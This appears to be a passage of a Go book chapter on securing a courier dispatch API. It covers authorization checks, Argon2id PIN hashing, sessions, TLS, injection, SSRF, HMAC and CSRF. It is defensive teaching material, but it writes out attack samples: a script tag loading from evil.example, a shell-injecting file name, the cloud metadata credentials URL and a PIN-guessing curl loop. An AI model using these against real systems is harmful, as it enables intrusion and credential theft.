---
title: Security
summary:
  A courier accepts an order in another courier's name. Repairing that leads to
  PINs, sessions, certificates, and everything else that strangers send you.
type: open
status: reviewed
tags: [go, security, authentication, authorization]
last-verified: 2026-12-30
chapter: 25
terms:
  authentication: "#one-line-of-it"
  authorization: "#one-line-of-it"
  salt: "#what-to-keep-of-a-pin"
  Argon2id: "#what-to-keep-of-a-pin"
  pepper: "#what-to-keep-of-a-pin"
  crypto/rand: "#random-means-cryptorand"
  session token: "#a-key-we-can-take-back"
  JSON Web Token: "#do-you-need-a-jwt"
  InsecureSkipVerify: "#the-certificate-error-that-went-away"
  injection: "#a-note-from-selma"
  SSRF: "#our-server-their-errand"
  HMAC: "#is-that-really-the-cash-register"
  CSRF: "#the-day-nadia-gets-a-login-page"
  FIPS 140-3: "#keeping-our-own-secrets"
---

# Security

## TL;DR

- Take the caller's identity from a session, never from the request body. Then
  compare it with the owner of the object, in every handler that is given an id.
- Hash PINs and passwords with Argon2id. Count an attempt before you check it,
  or parallel guesses all slip through together.
- Make tokens with `rand.Text`, store only their SHA-256, and delete the row
  when they should stop working.
- Text from outside does harm where something reads it as an instruction. Pass
  it separately from the SQL, the command, or the page.
- Leave Go's TLS defaults alone. For a certificate of your own, set `RootCAs`,
  and never `InsecureSkipVerify`.

## Joost, signed in as Wim

Wim Dekker is waiting for his coffee when his phone thanks him for accepting an
order. He hasn't accepted anything. It's Thursday 7 January, twenty past one,
and the food is at the Saffron Room, ten minutes away. Wim is an obliging man,
so he cycles over. The kitchen tells him that a courier has already been.

The courier was Joost, who got a new phone that morning. The app asks for your
courier number once, when you install it, and Joost got one digit wrong. From
then on he saw Wim's offers, and what he tapped counted as Wim's answer.

Ines, who builds Dispatch with Kofi, was relieved for about a minute. Nobody had
broken in. Then she thought about it from the other side. If a typing error can
accept an order in Wim's name, so can anybody who can type, and the numbers run
from 200 to 519.

You can do what Joost did, on your own machine and against our own server. Start
an empty Postgres and set `DATABASE_URL` as in [chapter 18](./databases.md).
Then run the old version from `code/dispatch-flat`. The two clock settings put
it in our Tuesday evening, and the third gives you ten minutes to accept an
offer instead of 45 seconds:

```sh
export DISPATCH_CLOCK_START=2027-01-12T18:40:00Z
export DISPATCH_CLOCK_EPOCH=$(date +%s)
export DISPATCH_OFFER_TTL=10m DISPATCH_TELEMETRY=none
GOWORK=off go run ./cmd/dispatchd
```

It has made its tables by now, so load `seed.sql` from a second terminal, again
as in chapter 18. Offer Bram Visser's dinner to the couriers nearby:

```sh
$ curl -X POST localhost:8080/orders/1048211/offers
{"offers":[{"id":1,"order_id":1048211,"courier_id":212,"meters":30,...},
{"id":2,"order_id":1048211,"courier_id":217,"meters":481,...},
{"id":3,"order_id":1048211,"courier_id":206,"meters":483,...}]}
```

Offer 1 is Wim's. You aren't Wim. Accept it:

```sh
$ curl localhost:8080/offers/1/accept -d '{"courier_id":212}'
{"id":1048211,"restaurant_id":1644,"restaurant":"Quiet Table",...
"status":"assigned","courier_id":212,"ready_at":"2027-01-12T18:38:00Z",...
"tracking_url":"http://127.0.0.1:8080/track/K7QXN2M4RVH8C5TWY3PDA6JZBE"}
```

(We've broken the lines and left some fields out.) The order is assigned to
courier 212, and his phone is about to thank him. Look at the last field, too.
That's the private link with which Bram follows his food, and we've just given
it to whoever asked.

### One line of it

Here is the [handler](./code/dispatch-flat/internal/dispatch/api.go), without
its `if err != nil` blocks:

```go
func (a *API) accept(w http.ResponseWriter, r *http.Request) error {
	id, err := pathID(r)
	// ...
	req, err := decode[courierRequest](w, r)
	// ...
	order, err := a.Store.Accept(r.Context(), id, req.CourierID)
	// ...
	return a.respondOrder(w, http.StatusOK, order)
}
```

The store does check who the offer belongs to. Its query says
`WHERE id = $1 AND courier_id = $2`, and it has a test. But `$2` is
`req.CourierID`, which means that the caller supplies both the claim and the
evidence for it.

Two questions got mixed up here. _Authentication_ asks who is calling.
_Authorization_ asks whether that caller may do this, to this offer. The handler
skipped the first and let the request answer it. OWASP, which keeps a list of
the worst mistakes in APIs, puts the missing check per object in first
place.[^bola]

The line had been reviewed, too. Everybody who read it knew that the app sends
the right number.

### Hiding the number

Kofi's first idea was to stop using numbers that a person can guess. Go 1.27 has
a `uuid` package, so offer 1 could become something with 122 random bits in it.

It would have made Joost's mistake less likely. It leaves the hole open, because
an identifier gets around. It's in links, in logs, in a screenshot that Ruben
asks for when he does customer support. OWASP recommends random identifiers
_and_ a check on every request that uses one.[^bola] We made the check, and kept
the short numbers that people can read to each other over the phone.

## The same request, after the repair

The repaired service is in `code/dispatch`. Stop the old server, and start this
one in the same terminal, on the same database. It wants a token for staff, and
we give it one that you must never use anywhere else:

```sh
export DISPATCH_STAFF_TOKEN=local-staff-token-not-a-secret
go run ./cmd/dispatchd
```

Load [`seed-access.sql`](./code/seed-access.sql), which gives two couriers a
PIN, in the way you loaded the other file. Then send the request that worked a
minute ago:

```sh
$ curl -i localhost:8080/offers/1/accept -d '{"courier_id":212}'
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Www-Authenticate: Bearer
...

{"error":"sign in first"}
```

It doesn't matter any more what the body says. So sign in, as courier 217, who
really exists and has every right to be here:

```sh
$ curl localhost:8080/sessions -d '{"courier_id":217,"pin":"271828"}'
{"token":"U4RVCCMLNYBPV7OSKSJFTADMJB",
"expires_at":"2027-01-13T06:40:03.099702Z"}
$ JET=...   # the token from the line above
$ curl -i localhost:8080/offers/1/accept -d '{"courier_id":212}' \
    -H "Authorization: Bearer $JET"
HTTP/1.1 404 Not Found
Content-Type: application/json
...

{"error":"accept offer 1: not found"}
```

Offer 1 exists. We've seen it. For courier 217 it doesn't, and offer 999, which
really doesn't exist, gets the same answer except for the number.

It took three tables to get here, for PINs, attempts, and sessions, and one
changed argument. The sign-in itself is in
[`internal/access`](./code/dispatch/internal/access/service.go).

## What to keep of a PIN

The six digits were Marit's decision. She manages the couriers, and she has to
read them out over the phone, to 320 people, some of whom are cycling.

The server must be able to check a PIN without knowing it, so that a stolen
backup isn't a list of PINs. You store a hash. The question is which one, and
for six digits the usual answer is a poor one. There are only a million of them.
[`pins`](./code/libs/pins/main.go) has a copy of the hash and tries them all,
first with SHA-256 and then with a hash made for passwords:

```text
SHA-256:  482915, after 85ms
Argon2id: 15.6ms a guess, 4h20m0s for all of them
```

A fast hash lasts a fraction of a second. _Argon2id_ is slow on purpose, and it
needs 19 MiB of memory for each guess. That's a nuisance if you hoped to run
thousands side by side on a graphics card. OWASP's advice for passwords names
these settings as the minimum.[^passwords] This is
[`HashPIN`](./code/dispatch/internal/access/pin.go), and `argon2` comes from
`golang.org/x/crypto`:

```go
func HashPIN(pin string) string {
	salt := make([]byte, saltBytes)
	_, _ = rand.Read(salt) // never fails
	key := argon2.IDKey([]byte(pin), salt,
		argonTime, argonMemory, argonThreads, keyBytes)
	b64 := base64.RawStdEncoding
	return fmt.Sprintf("$argon2id$v=%d$m=%d,t=%d,p=%d$%s$%s",
		argon2.Version, argonMemory, argonTime, argonThreads,
		b64.EncodeToString(salt), b64.EncodeToString(key))
}
```

The _salt_ is random and different for each courier. Without one, a thief would
hash the million PINs once and look up all 320 couriers in the result. With one,
every courier has to be attacked separately. It isn't a secret, so it's stored
in plain sight, together with everything else that a check needs:

```text The stored form of one PIN, part by part
 $argon2id $v=19 $m=19456,t=2,p=1 $xaXbloYrfknyvJ52UtOn1A $NmmSoJY3P8...
 ───┬───── ─┬─── ───────┬──────── ───────────┬─────────── ──────┬──────
    │       │           │                    │                  │
 function  version   KiB, passes,           salt            the result
                     lanes
```

_Figure: The settings travel with each hash, so we can raise them next year and
still check the PINs from this year._

`verifyPIN` takes this string apart, repeats the calculation with the same salt
and settings, and compares:

```go
got := argon2.IDKey([]byte(pin), salt, time, memory, threads, uint32(len(want)))
return subtle.ConstantTimeCompare(got, want) == 1, nil
```

`bytes.Equal` may stop at the first byte that differs, so the time it takes says
something about how much was right. `subtle.ConstantTimeCompare` takes as long
for a near miss as for a wild one, if both have the right length.[^subtle] Use
it, or `hmac.Equal`, whenever one side of a comparison is secret.

Now read the second line of the output again. Four hours and twenty minutes is
one core of a laptop, for the whole million. If we made Wim wait a full second
for each check, that core would still be done in twelve days. A thief can rent
more cores. Six digits are too few to stand on their own. NIST asks for at least
15 characters when a password is the only thing you check.[^nist]

What helps is a second secret that isn't in the database, called a _pepper_. Put
the Argon2id result through an HMAC, a hash mixed with a key, which we'll need
again for Selma's cash register. The key comes from the configuration, and what
you store is the outcome. Whoever has only the table then has nothing to try
guesses against.[^passwords]

Dispatch doesn't do it yet, so a stolen copy of our table gives up its PINs. We
can still add it to the hashes we have, without asking anybody for a PIN, since
it goes on top. Changing the key later is the hard part, because then everybody
needs a new PIN. So keep it apart from the database and its backups. And don't
expect it to help against somebody who guesses at the front door.

### Random means crypto/rand

`rand.Read` above is from `crypto/rand`. Since Go 1.24 it never returns an
error, and if the system can't supply random bytes the program ends.[^go124]
There's a package with a similar name for dice and shuffling, `math/rand/v2`.
Salts, tokens, and keys never come from that one, and exercise 3 shows why.

When you want text, `rand.Text` (Go 1.24) returns a string with at least 128
random bits, today in 26 letters and digits. Later versions may return more, so
don't make your column `char(26)`.[^rand]

## Count first, then look

The hash protects a stolen table. It does nothing about somebody who tries PINs
at the front door, so there is a limit of five attempts per courier in fifteen
minutes. Our first version of it read the number of failures, checked the PIN,
and added one if it was wrong.

Send that version twenty guesses at the same moment. All twenty read zero before
any of them has written one, and all twenty are checked. It's the race of
[chapter 9](./sync-and-memory-model.md), moved into a table. So `SignIn` counts
before it looks, and counts everybody:

```go
now := s.deps.Now()
// Count before checking: parallel guesses must not all see a low count.
attempts, err := s.deps.Repository.Attempt(ctx, courierID, now, attemptWindow)
if err != nil {
	return Session{}, fmt.Errorf("count sign-in attempt: %w", err)
}
if attempts > maxAttempts {
	return Session{}, ErrTooManyAttempts
}
if err := s.checkPIN(ctx, courierID, pin); err != nil {
	return Session{}, err
}
if err := s.deps.Repository.ResetAttempts(ctx, courierID); err != nil {
	return Session{}, fmt.Errorf("reset sign-in attempts: %w", err)
}
```

If the counter can't be reached, nobody signs in. `Attempt` is one statement in
[Postgres](./code/dispatch/internal/access/postgres/postgres.go), and it returns
the number that this request has drawn:

```sql
INSERT INTO sign_in_attempts AS a (courier_id, attempts, window_start)
VALUES ($1, 1, $2)
ON CONFLICT (courier_id) DO UPDATE SET
	attempts = CASE WHEN a.window_start <= $3 THEN 1 ELSE a.attempts + 1 END,
	window_start = CASE WHEN a.window_start <= $3 THEN $2 ELSE a.window_start END
RETURNING attempts
```

`$3` is fifteen minutes ago. Postgres guarantees that such a statement either
inserts or updates, even when many arrive together.[^pg] Here are the twenty
guesses against the running server:

```sh
$ for i in $(seq 100001 100020); do
    curl -s -o /dev/null -w '%{http_code}\n' localhost:8080/sessions \
      -d "{\"courier_id\":212,\"pin\":\"$i\"}" &
  done | sort | uniq -c
   5 401
  15 429
```

For the next fifteen minutes the right PIN gets a 429 too. If it didn't, the
sixth guess would still tell you something. We need Wim again in a moment, so do
what Ines does when Marit calls about a courier who can't get in:

```sh
$ docker compose exec postgres psql -U dispatch \
    -c "DELETE FROM sign_in_attempts WHERE courier_id = 212"
DELETE 1
```

### Courier 999

`checkPIN` has one more trick in it. Ask for a courier who doesn't exist, and
the honest thing would be to say so at once. But then a stranger could find out
which numbers are real, by the text of the answer or by how fast it came.

```go
hash, err := s.deps.Repository.PINHash(ctx, courierID)
unknown := errors.Is(err, ErrNotFound)
if unknown {
	hash = s.decoy
} else if err != nil {
	return fmt.Errorf("read PIN of courier %d: %w", courierID, err)
}
select {
case s.slots <- struct{}{}:
	defer func() { <-s.slots }()
case <-ctx.Done():
	return ctx.Err()
}
```

`decoy` is the hash of a random string. Courier 999 costs us the same
calculation as Wim and gets the same words. Below that, `slots` is the semaphore
of [chapter 10](./context-and-patterns.md). At most four PINs are hashed at a
time. At 19 MiB each, a hundred strangers would otherwise take two gigabytes
before anybody has signed in.

The decoy has a price. Our limit counts per courier, and a stranger can invent
couriers. Every new number costs us a hash and leaves a row behind, and
meanwhile Wim waits in the same line for one of the four slots. Only a limit per
address, or for all sign-ins together, stops that, and it has to come before the
hash.

### What five attempts don't stop

Five guesses in fifteen minutes are 480 a day. For Wim alone, a guesser needs
almost three years to get through half of the PINs. Somebody who doesn't care
_which_ courier they become can use all 320 accounts, which makes 153,600
guesses a day. At that rate, expect the first one to open after about a week.
That's with PINs drawn at random, as ours are. If Marit had let people choose,
somebody would have 123456.

And there's the opposite problem. Anybody can type Wim's number and five wrong
PINs, and do it again every quarter of an hour. A session he already has goes on
working. But if his has run out, he can't start his shift. OWASP warns about
both sides: count per account, since guesses can come from many addresses, and
expect the lock to be used against its owner.[^authn]

So a public service needs a second limit in front of this one, per address or
for sign-ins in total. The proxy is a good place for it. Dispatch doesn't have
one, and exercise 7 asks you to design it. For the courier who is locked out all
the same, there has to be a person he can call. Ours is Marit.

## A key we can take back

Wim's phone sends his position every few seconds. It can't ask him for his PIN
each time, and it shouldn't remember the PIN either. So a successful sign-in
returns a _session token_, a random string that stands for him until tomorrow
morning:

```go
session := Session{Token: rand.Text(), ExpiresAt: now.Add(s.deps.SessionTTL)}
err = s.deps.Repository.SaveSession(
	ctx, sha256.Sum256([]byte(session.Token)), courierID, now, session.ExpiresAt)
```

Sign in as Wim, with PIN 482915, and look at what each side has kept:

```sh
$ curl localhost:8080/sessions -d '{"courier_id":212,"pin":"482915"}'
{"token":"FX4UUBYI5LIM2PZKCQIMCLTPGI",
"expires_at":"2027-01-13T06:40:03.209513Z"}
$ docker compose exec postgres psql -U dispatch -c \
    "SELECT courier_id, encode(token_hash, 'hex') AS token_hash FROM sessions"
 courier_id |                            token_hash
------------+------------------------------------------------------------------
        217 | ba9384c1c2aa67f712d8134d094dfe62721cb8fbaef3abd46ce6923d7ec5cb98
        212 | 52a994ad472f9390aff4102461c4681cfc17e7ecb1f1227ad69bca2823d292cb
(2 rows)
```

This time SHA-256 is the right choice. Nobody can try all values of 128 random
bits, so there is nothing to slow down. And the check has to be quick, because
every request does it. A thief with a copy of this table can't sign in with
it.[^session]

The phone sends the token in a header, `Authorization: Bearer ...`. Whoever
bears the token is Wim, for all the server knows. So it travels only over an
encrypted connection, it's never logged, and it doesn't go into a URL, where
histories and logs would keep it.[^bearer] When Wim signs out, we delete the
row:

```sh
$ WIM=...   # his token
$ curl -X DELETE localhost:8080/sessions -H "Authorization: Bearer $WIM"
$ curl localhost:8080/couriers/212/offers -H "Authorization: Bearer $WIM"
{"error":"sign in first"}
```

If he loses the phone, he can't sign out on it. Then Ines deletes his rows in
the database, and she has to remember them when Marit gives somebody a new PIN,
too. A new PIN doesn't end the sessions that the old one opened. Exercise 8 is
about that.

Staff have no sessions. They share one token from the configuration, and that's
a shortcut we regret. All the service knows about a payout is that staff ran it.
It can't say whether that was Nadia, the head of finance, or somebody who had
looked over her shoulder.

### Do you need a JWT?

Somebody always asks. A _JSON Web Token_ carries the claims in the token itself,
"courier 212, until 06:40", with a signature.[^jwt] A server that has the key
can check it without asking a database. That is a real advantage when many
services have to recognize a caller whom one of them signed in.

The price is that you can't take it back. Wim signs out, and his token is good
until the time written in it. To end it earlier you need a list of revoked
tokens, and then every request asks a database again.

We have one service, and it's going to ask Postgres about the offer anyway. A
random string is less to get wrong.

If you do have the many services, take a maintained library and tell it exactly
what to accept. The standard's own list of advice begins with the algorithm. The
token names it, an attacker can write `none` there, and some libraries have
believed it.[^jwt-bcp] So allow only the ones you chose. Require the issuer, the
audience, and an expiry date. `github.com/golang-jwt/jwt/v5` (v5.4.0,
November 2026) accepts a token without an expiry unless you pass
`WithExpirationRequired`.[^jwt-lib]

## Whose offer is it?

With a token we know who is calling. The router looks it up and puts the caller
into the request's context, and a small wrapper in
[`httpx`](./code/dispatch/internal/platform/httpx/auth.go) hands the number to
the handler:

```go
func CourierOnly(
	h func(http.ResponseWriter, *http.Request, int64) error,
) HandlerFunc {
	return SignedIn(func(w http.ResponseWriter, r *http.Request, c Caller) error {
		if c.Staff {
			return ErrForbidden
		}
		return h(w, r, c.CourierID)
	})
}
```

And this is the repaired line, the one that sent Wim to the Saffron Room:

```go
func (a api) accept(
	w http.ResponseWriter, r *http.Request, courierID int64,
) error {
	id, err := httpx.PathID(r)
	// ...
	order, err := a.service.Accept(r.Context(), id, courierID)
```

The query in the store hasn't changed by a character. It still compares the
offer with a courier, and now the courier comes from the session. The body isn't
read at all.

Having a session isn't enough for the other routes, though. The path
`/couriers/212/offers` has a number in it too, and courier 217 can type it. So
every id from outside is compared with the caller, in the handler or in the
query:

```go
if !caller.MayActFor(id) {
	return httpx.ErrNotFound
}
```

There is no place where this can be done once for all routes, because only the
handler knows what the number means. What you can do is make it hard to forget.
A handler registered with `CourierOnly` is given the courier, and one registered
with `StaffOnly` never runs for anybody else. A route that is registered with
neither is one you'll notice in the review:

```go
router.Handle("POST /orders", status, httpx.StaffOnly(a.add))
router.Handle("GET /orders/{id}", status, httpx.SignedIn(a.show))
router.Handle("POST /offers/{id}/accept", status, httpx.CourierOnly(a.accept))
```

```mermaid
flowchart LR
  accTitle: Three checks before an offer is accepted
  accDescr: A request without a valid token gets 401. A valid token of the wrong kind gets 403. A courier asking for somebody else's offer gets 404. Only the owner of the offer reaches the acceptance.
  T{Valid token?} -->|no| A[401]
  T -->|yes| K{A courier?}
  K -->|no| B[403]
  K -->|yes| O{Own offer?}
  O -->|no| C[404]
  O -->|yes| D[Try to accept]
```

_Figure: The first two checks need only the token, and the third needs the
offer, so it happens in the query._

Both refusals from the terminal are in it. The request without a token ended
at 401. Courier 217 got past the first two questions and ended at 404, because
the offer is Wim's. The staff token is genuine as well, but it stops at the
second question, because only couriers accept offers.

Why 404 for somebody else's offer, and not 403? Because 403 says that the offer
exists. The HTTP standard allows a server to hide that by answering 404.[^http]
It only works if both cases look alike in every way, so check the owner before
anything else about the offer. Otherwise a stranger gets "order was taken" for a
real offer and "not found" for an invented one.

We tested the refusals as hard as the rest.
[`TestWhoMayCallWhat`](./code/dispatch/internal/app/app_test.go) calls every
protected route without a token, with a wrong one, and as the wrong kind of
caller. When Ines adds a route, that table is where the review starts.

### A link for Bram

The first program of this book let anybody who can count follow anybody's food.
Bram has no account, and we don't want to make him open one to find out where
his kunefe is. So the link itself is the permission. `rand.Text` makes a new
token for each order:

```sh
$ curl localhost:8080/track/K7QXN2M4RVH8C5TWY3PDA6JZBE
{"order_id":1048211,"restaurant":"Quiet Table","status":"assigned"}
$ curl localhost:8080/orders/1048211
{"error":"sign in first"}
```

Here an identifier that can't be guessed is the right tool. The link opens one
order, for reading, and says nothing about money or who the courier is. Bram may
send it to his sister, and she can see the same. So can whoever finds it next
year, including the way that the courier rode.

It breaks the rule about tokens in URLs, with our eyes open, because a link has
to be one. So the token is kept out of our own logs and traces
([chapter 20](./logs-metrics-traces.md)), and couriers are no longer shown it.
Unlike a session token, it's stored as it is, because staff have to be able to
send it again. Two things are still missing. Our links don't expire, and we
can't withdraw one.

## The certificate error that went away

All of this fails if somebody can read the token on its way. In front of
Dispatch stands a proxy that speaks TLS, the encryption behind `https`. Dispatch
itself is a client of others, though, and that's where Go programmers get hurt.

In November, Nadia's accounting system moved to a server in the office, with a
certificate that the company had signed itself. Our export stopped:

```text
tls: failed to verify certificate: x509: certificate signed by unknown
  authority
```

Ines searched for that sentence, and the most popular answer was one line long.
The export worked again. This is what the line does, against a server that is
[pretending to be somebody else](./code/lessons/security/security_test.go):

```go
hasty := &http.Client{Transport: &http.Transport{
	TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
}}
```

```text
impostor got: Bearer staff-token
```

The connection is still encrypted, and the other end can be anybody. TLS does
two jobs, and `InsecureSkipVerify` switches off the one that decides whom you're
talking to. The error had been right. Nobody had told our program about the
company's certificate authority, so tell it:

```go
roots := x509.NewCertPool()
if !roots.AppendCertsFromPEM(ca) { // the authority's certificate, from a file
	return errors.New("no certificate in the file")
}
transport := http.DefaultTransport.(*http.Transport).Clone()
transport.TLSClientConfig = &tls.Config{RootCAs: roots}
client := &http.Client{Transport: transport, Timeout: 10 * time.Second}
```

Now the certificate is checked, and so is the name in it. The clone keeps
everything else that a client from [chapter 17](./http-servers-and-clients.md)
should have. A pool of your own replaces the system's. If the same client also
has to reach the public internet, start from `x509.SystemCertPool` and append to
that.

Beyond `RootCAs`, leave `tls.Config` alone. Go's defaults accept TLS 1.2 and 1.3
and nothing older,[^tls] and they improve when you upgrade Go and raise the `go`
line in your `go.mod`. A list of cipher suites copied from a blog post in 2019
stays in 2019. The best example is in that same test. We asked the connection
how the two sides had agreed on a key, with `resp.TLS.CurveID` (Go 1.25):

```text
X25519MLKEM768
```

That is a _hybrid_ exchange, made of one classical method and one meant to
withstand a quantum computer. It holds as long as either of them does.[^hybrid]
It has been the default since Go 1.24, and 1.26 added two more.[^go124][^go126]
We never wrote a line for it. Two things can keep it from you. A program whose
`go` line is older than those versions keeps the older default
([chapter 11](./modules-and-versions.md#old-behavior-on-request)). And one that
sets `CurvePreferences` itself gets only what's on its own list.

If your Go server does face the internet, the certificate has to be renewed
without a person who remembers. Let the proxy or
`golang.org/x/crypto/acme/autocert` do it, and have something outside check the
expiry date that visitors see.

> [!NOTE]
> Go 1.28: `crypto/tls` clients check a server's certificate against a local
> revocation cache, in programs that target Go 1.28 or later. A certificate that
> the cache lists as revoked fails the handshake. Another program has to keep
> the cache filled. By default, a missing cache, or one that knows nothing about
> the certificate, isn't an error.[^go128]

## A note from Selma

Selma owns Quiet Table, and restaurants can add a note for the courier. Hers
says "No nuts!". Somebody else's says this:

```text
No nuts!<script src="//evil.example/x.js"></script>
```

As long as it's a string in Go, it's harmless. It becomes a problem when it
arrives somewhere that reads part of it as an instruction, which is what
_injection_ means. The receipt page is such a place. Here is the same template,
parsed by `text/template` and by `html/template`:

```go
const receipt = "<p>{{.}}</p>\n"
```

```text
<p>No nuts!<script src="//evil.example/x.js"></script></p>
<p>No nuts!&lt;script src=&#34;//evil.example/x.js&#34;&gt;&lt;/script&gt;</p>
```

The two packages have the same functions, so the wrong import compiles, and it
even works until the first angle bracket. `html/template` knows whether a value
lands in text, in an attribute, or in a script, and escapes it for that place.
It trusts whoever wrote the template.[^template] Converting a value to
`template.HTML` turns the protection off for that value, so search for it in
reviews.

There is no function that cleans a string for every purpose, because each place
has its own idea of what is special. The way out is always the same. Hand over
the instruction and the data separately, and let the package at the border put
them together.

SQL is the famous case. In Dispatch each query is a constant, and the values
travel beside it as `$1` and `$2`, so Postgres never reads them as SQL.[^sqli]
[Chapter 18](./databases.md) has the details, and what to do about a column
name.

A shell is the same problem with fewer people watching. A photo is called
`pide.jpg; echo and anything else`, and we hand it to a program that makes it
smaller. `echo` plays that program here:

```go
out, err := exec.Command("sh", "-c", "echo resizing "+name).Output()
```

```text
resizing pide.jpg
and anything else
```

The shell saw a semicolon and ran a second command. Leave the shell out, and the
name stays one argument, whatever is in it:

```go
out, err = exec.Command("echo", "resizing", name).Output()
```

```text
resizing pide.jpg; echo and anything else
```

One trap remains. A file called `-o/etc/passwd` is one argument too, and the
program you call may take it for an option. Choose the names of files yourself.

Then there is the log, which is read by people. A restaurant registers under a
name with a line break in it, and `log.Print` writes two lines. The second one
is a lie:

```text
new restaurant Quiet Table
2027/01/12 18:40:00 staff signed in from 127.0.0.1
```

With `log/slog` the name is a value, and the break is written as `\n`. All of it
stays on one line, inside quotes.

In the headers of a response, `net/http` replaces line breaks in a value with
spaces, and on HTTP/2 it drops the value.[^header] So nobody can smuggle in a
second header that way. It can't know whether the value makes sense. If a
sign-in page sends people on to `?next=...`, choose the page from a list of your
own. Otherwise yours vouches for somebody else's. "It starts with a slash" isn't
a check, because `//free-pizza.example` does too.

File names go through an `os.Root` (Go 1.24), which refuses to leave its
directory. [Chapter 15](./files-and-streams.md) tries it with `..`, with links,
and with an archive.

### What the error gives away

Sent a string where it wanted a number, the server from the beginning of this
chapter answered in Go:

```sh
$ curl localhost:8080/offers/1/accept -d '{"courier_id":"212"}'
{"error":"invalid request: body: json: cannot unmarshal JSON string into Go
int64 within \"/courier_id\""}
```

A stranger learns what the server is written in and which library it uses.
Whoever writes the courier app has to know Go to understand it. The repaired
service
[translates the error](./code/dispatch/internal/platform/httpx/explain.go) and
puts the original into the log. Without a token, the only body it reads is the
one that signs somebody in, so that's where to try it:

```sh
$ curl localhost:8080/sessions -d '{"courier_id":"212","pin":"482915"}'
{"error":"invalid request: /courier_id must be a whole number"}
```

Checking the shape isn't checking the sense. `encoding/json/v2` sees to it that
a latitude is a number, and 4,000 is a number. Test the range after decoding, in
the type that owns the rule.

## Our server, their errand

Leyla has a wish from product. Restaurants would paste a link to a photo of a
dish, and Dispatch would fetch it. It's an afternoon's work with `http.Get`.
Then Ines asks what happens when the link is this:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

On a server at Amazon, a service for that machine alone answers at that address.
It gives the name of the role that the machine runs as. With the name added to
the link, it hands out the temporary keys of that role. (A newer version of the
service wants a token first, if you've made it compulsory.)[^imds] Nobody
outside can reach it. Our server can, and it has just offered to fetch things
for strangers. That's _server-side request forgery_, or SSRF.

So we check the link first. The photo service is at `photos.example`:

```go
strings.HasSuffix(u.Host, "photos.example")
```

`evilphotos.example` passes. Compare the whole host with `==`, or look it up in
a list of hosts you've chosen, and it's a good check. If all the photos come
from two or three partners, that's most of the work. Store the address of each
partner in the configuration and let the restaurant send only a file
name.[^ssrf] Require `https`, and turn off redirects with `CheckRedirect`, or
the host you checked can send you to one you didn't.

Leyla wants any address in the world. Then checking the text can't work, since a
harmless name can resolve to `10.0.0.5`. You could look the name up yourself,
check the address, and then fetch. But the client looks it up again, and by then
the answer may be a different one. Your lookup gets a public address, and it
passes. The client's lookup, a moment later, gets `10.0.0.5`, and the request
goes there. The check has to sit where the connection is made, and `net.Dialer`
has a place for it. `Control` is called for each connection, after the name has
become an address and before anything is sent:

```go
dialer := &net.Dialer{
	Timeout: 3 * time.Second,
	Control: func(_, address string, _ syscall.RawConn) error {
		to, err := netip.ParseAddrPort(address)
		if err != nil {
			return err
		}
		ip := to.Addr().Unmap().WithZone("")
		for _, p := range blocked {
			if p.Contains(ip) {
				return fmt.Errorf("%s is one of ours", ip)
			}
		}
		return nil
	},
}
return &http.Client{
	Timeout:   10 * time.Second,
	Transport: &http.Transport{DialContext: dialer.DialContext},
}
```

`blocked` is a list of prefixes, `127.0.0.0/8` and `10.0.0.0/8` and nine more,
in [`fetch.go`](./code/lessons/security/fetch.go). We gave this client three
links, the last one in a disguise that `Unmap` takes off:

```text
http://169.254.169.254/latest/meta-data/  169.254.169.254 is one of ours
http://127.0.0.1:8080/shifts              127.0.0.1 is one of ours
http://[::ffff:10.0.0.5]/                 10.0.0.5 is one of ours
```

A redirect from a harmless site ends in the same place, because following it
makes a new connection. Don't let `netip.Addr.IsPrivate` tempt you to save the
list. Its documentation says that it isn't meant for access control,[^netip] and
it is false for the first two of these.

The transport has no `Proxy`, on purpose. With one, `Control` would see the
address of the proxy, and every link would pass.

A list of what's forbidden always misses something, such as the public address
of our own admin page. So the machine that does the fetching should be one that
can't reach anything interesting, with a firewall that agrees. Limit the time
and the size of what comes back, too. We told Leyla all this, and she asked
whether restaurants couldn't upload the photo. They can.

## Is that really the cash register?

The cash register in Selma's kitchen calls us when food is ready:
`{"ready":1048211}`. A courier starts cycling because of that message, so we'd
like to know that it came from her. A token would do. But the message passes
through the register company's servers, and we also want to know that nobody
changed it.

An _HMAC_ is a hash of a message mixed with a key that only the two sides have.
The sender computes it and puts it in a header. We compute it again:

```go
// Tag proves that whoever made it knew key and had exactly this body.
func Tag(key, body []byte) []byte {
	mac := hmac.New(sha256.New, key)
	mac.Write(body) // a hash never returns an error
	return mac.Sum(nil)
}

// Authentic reports whether tag belongs to body.
func Authentic(key, body, tag []byte) bool {
	return hmac.Equal(Tag(key, body), tag)
}
```

"Exactly" is the word that people trip over. `{"ready": 1048211}`, with a space,
says the same thing and has another tag. So read the raw bytes, check them, and
only then decode. If you decode first and encode again for the check, you verify
a message that nobody sent. Exercise 5 has one of those.

A valid message can also be recorded and sent again tomorrow. Its tag is still
right, so it could send a courier to a counter with no food on it. Put a time
and an id under the signature, refuse what is old, and remember the ids for that
long. The Standard Webhooks specification describes three headers for this, and
they're good ones to copy if you're designing your own.[^webhooks]

## The day Nadia gets a login page

In [chapter 17](./http-servers-and-clients.md) a site for free pizza tried to
make Nadia's browser pay a week's wages. That attack, _cross-site request
forgery_, or CSRF, works because browsers attach cookies by themselves. Our
courier app puts its token in a header, so it isn't affected. A page for finance
would be.

`http.CrossOriginProtection` (Go 1.25) goes around the handlers and turns the
forged request away. This is the rest of that day, and it begins with the
cookie:

```go
return &http.Cookie{
	Name:     "__Host-session",
	Value:    token,
	Path:     "/",
	Expires:  expires,
	Secure:   true,
	HttpOnly: true,
	SameSite: http.SameSiteLaxMode,
}
```

`Secure` keeps it off unencrypted connections, and `HttpOnly` keeps scripts from
reading it. `SameSite=Lax` leaves it at home for most requests that another site
starts, though not when Nadia follows a link. The name isn't decoration.
Browsers that know the `__Host-` prefix accept such a cookie only if it is
`Secure`, has the path `/`, and names no domain. So another host under our
domain can't plant one.[^cookie]

`Lax` and the protection from chapter 17 both let a `GET` through. If
`GET /payouts/run` pays people, neither will save you, so nothing that changes
data may be a `GET`. Put the sign-in form behind the protection as well.
Otherwise free-pizza.example can sign Nadia in to an account of _its_ choosing,
and she types the next payout into that.[^csrf]

Make a new token at every sign-in, never keep one from before.[^session] And
signing out has to delete the row in `sessions`. Clearing the cookie only makes
Nadia's browser forget a key that still opens the door.

All of this is about other sites. A script that gets into our own page, through
a note like the one above, can click every button that Nadia can. Escaping is
